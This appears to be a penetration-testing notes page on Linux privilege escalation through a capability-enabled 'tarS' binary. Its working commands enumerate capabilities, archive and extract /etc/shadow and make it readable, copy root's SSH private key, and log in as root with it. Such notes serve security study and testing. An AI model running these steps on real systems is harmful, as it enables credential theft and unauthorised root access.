---
title: "tarS Capabilities: Reading Privileged Files on Linux"
description: >-
  Capabilities (tarS binary) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: spinner
layout:
  title:
    visible: true
---

# tarS Capabilities

## What It Is

Linux capabilities split root privileges into granular rights that can be assigned to binaries. Dangerous capabilities such as `cap_setuid+ep`, `cap_dac_read_search+ep`, or file write capabilities can bypass normal user restrictions. This specific page focuses on a capability-enabled **tarS** binary and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
getcap -r / 2>/dev/null
```

## Examples

## Privilege Escalation (Capabilities)

```bash
getcap -r / 2>/dev/null
```

Use `getcap` to enumerate file capabilities. Identify binaries that can read files outside the current user's normal permissions.

<figure><img src="../../.gitbook/assets/image (1749).png" alt=""><figcaption></figcaption></figure>

**Capture `/etc/shadow` with tarS**

Create an archive containing `/etc/shadow`:

```bash
tarS -cvf shadow.tar /etc/shadow
```

Extract the archive in `/tmp`, then relax permissions on the copied file so it can be read:

```bash
tar -xvf /tmp/shadow.tar -C /tmp/
chmod 644 /tmp/etc/shadow
```

<figure><img src="../../.gitbook/assets/image (1750).png" alt=""><figcaption></figcaption></figure>

**Capture the root SSH private key with tarS**

Capture the .ssh private key of the root user with the following command:

```bash
tarS -cvf id_rsa.tar /root/.ssh/id_rsa
```

<figure><img src="../../.gitbook/assets/image (1751).png" alt=""><figcaption></figcaption></figure>

**SSH connection with captured private key:**

Use the captured private key to establish an SSH connection to the root user on the local machine.

```bash
ssh -i id_rsa root@localhost -p 2082
```
